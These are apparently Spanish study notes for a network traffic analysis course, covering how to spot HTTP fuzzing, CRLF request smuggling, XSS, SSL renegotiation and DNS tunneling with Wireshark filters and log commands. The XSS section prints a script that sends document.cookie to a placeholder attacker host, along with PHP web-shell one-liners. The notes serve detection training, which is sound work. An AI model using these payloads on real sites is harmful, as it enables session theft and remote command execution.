---
tags:
  - nta
  - http
  - dns
  - xss
  - wireshark
---
## Conceptos Clave (TL;DR)

- Ataques de aplicación: fuzzing HTTP, host header / CRLF smuggling, XSS, SSL renegotiation, DNS enumeration/tunneling, telnet raro.

## HTTP - Fuzzing y enumeración

- Fuzzing de directorios: un host pide en rápida sucesión muchos archivos inexistentes (**404**).
```text
http
http.request
http.request and ((ip.src_host == <IP>) or (ip.dst_host == <IP>))
```
```bash
cat access.log | grep "192.168.10.5"
cat access.log | awk '$1 == "192.168.10.5"'
```
- Evasión del atacante: escalonar en el tiempo o repartir entre varias sources.

## HTTP - Host headers y CRLF smuggling

- Buscar Host headers raros (`127.0.0.1`, `admin`), verbos inusuales, User-Agents cambiados.
```text
http.request and (!(http.host == "192.168.10.7"))
http.response.code == 400
```
- **Request smuggling / CRLF**: `%0d%0a` (CRLF) mete una segunda request en una. Los **400** son el punto de partida; un **200** a la request oculta indica éxito. Ej.: CVE-2023-25690 (mod_rewrite/mod_proxy de Apache).

## XSS y Code Injection

- Síntoma: muchas requests a un "servidor" interno desconocido, con cookies/tokens en los parámetros.
- Origen típico: un comentario en la web con un `<script>` que exfiltra `document.cookie`.
```javascript
<script>window.addEventListener("load",function(){var r=new XMLHttpRequest();r.open("GET","http://ATACANTE:5555?cookie="+encodeURIComponent(document.cookie));r.send();});</script>
```
- Inyección de código PHP: `<?php system($_GET['cmd']); ?>` o `<?php echo \`whoami\` ?>`.
- Prevención: sanitizar el input y no interpretarlo como código.

## SSL Renegotiation

- HTTPS = HTTP sobre TLS/SSL (handshake: Client Hello -> Server Hello -> Certificate -> Key Exchange -> session keys -> Finished).
```text
ssl.record.content_type == 22    # solo mensajes de handshake
```
- Señales: **múltiples Client Hello** del mismo cliente en poco tiempo; handshakes fuera de orden (Client Hello tras completar el handshake). Fines: DoS, forzar cipher débil, cryptanalysis. (Ver también Heartbleed, CVE-2014-0160.)

## DNS

| Record | Uso |
|---|---|
| A / AAAA | Nombre -> IPv4 / IPv6 |
| CNAME | Alias |
| MX | Servidor de correo |
| NS | Name server autoritativo |
| PTR | Reverse lookup (IP -> nombre) |
| TXT | Texto (abusado en tunneling) |
| SOA | Info administrativa de la zona |

- **DNS enumeration**: mucho tráfico DNS de un host, a veces terminando en `ANY`.
- **DNS tunneling**: muchos registros **TXT** de un host con datos (a veces base64, doble o triple encode, o cifrados). Fines: exfiltración, C2, bypass de FW/proxy, DGAs.
```text
dns
```
```bash
echo '<base64>' | base64 -d | base64 -d | base64 -d
```
- Vigilar también **IPFS** (`cloudflare-ipfs.com/ipfs/...`): almacenamiento P2P de archivos maliciosos, difícil de detectar.

## Skills Assessment

- `funky_dns.pcap` -> DNS Tunneling (muchos TXT con datos codificados).
- `funky_icmp.pcap` -> ICMP Tunneling (data grande en ICMP).
